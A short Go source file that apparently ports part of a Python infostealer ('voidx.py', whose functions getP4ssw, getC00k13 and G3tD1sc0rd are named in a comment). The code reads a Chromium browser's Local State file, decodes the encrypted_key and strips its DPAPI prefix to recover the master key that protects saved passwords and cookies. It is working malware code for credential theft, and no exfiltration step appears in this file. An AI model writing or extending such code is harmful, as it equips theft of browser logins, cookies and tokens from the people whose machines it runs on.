package crypto

import (
	"encoding/base64"
	"encoding/json"
	"errors"
	"fmt"
	"os"
)

// LoadMasterKey lê "Local State", base64-decoda os_crypt.encrypted_key,
// remove os 5 bytes do prefixo "DPAPI" e chama Unprotect.
// Espelha as linhas do getP4ssw/getC00k13/G3tD1sc0rd do voidx.py.
func LoadMasterKey(localStatePath string) ([]byte, error) {
	raw, err := os.ReadFile(localStatePath)
	if err != nil {
		return nil, err
	}

	var localState struct {
		OSCrypt struct {
			EncryptedKey string `json:"encrypted_key"`
		} `json:"os_crypt"`
	}
	if err := json.Unmarshal(raw, &localState); err != nil {
		return nil, fmt.Errorf("local state: %w", err)
	}

	enc, err := base64.StdEncoding.DecodeString(localState.OSCrypt.EncryptedKey)
	if err != nil {
		return nil, fmt.Errorf("encrypted_key base64: %w", err)
	}
	// Python faz master_key[5:] sem validar; mantemos o corte com guarda de tamanho.
	if len(enc) < 5 {
		return nil, errors.New("crypto: encrypted_key curto demais")
	}
	if string(enc[:5]) != "DPAPI" {
		return nil, errors.New("crypto: encrypted_key sem prefixo DPAPI")
	}

	master, err := Unprotect(enc[5:])
	if err != nil {
		return nil, err
	}
	if len(master) != 32 {
		return nil, fmt.Errorf("crypto: master key com %d bytes (esperado 32)", len(master))
	}
	return master, nil
}
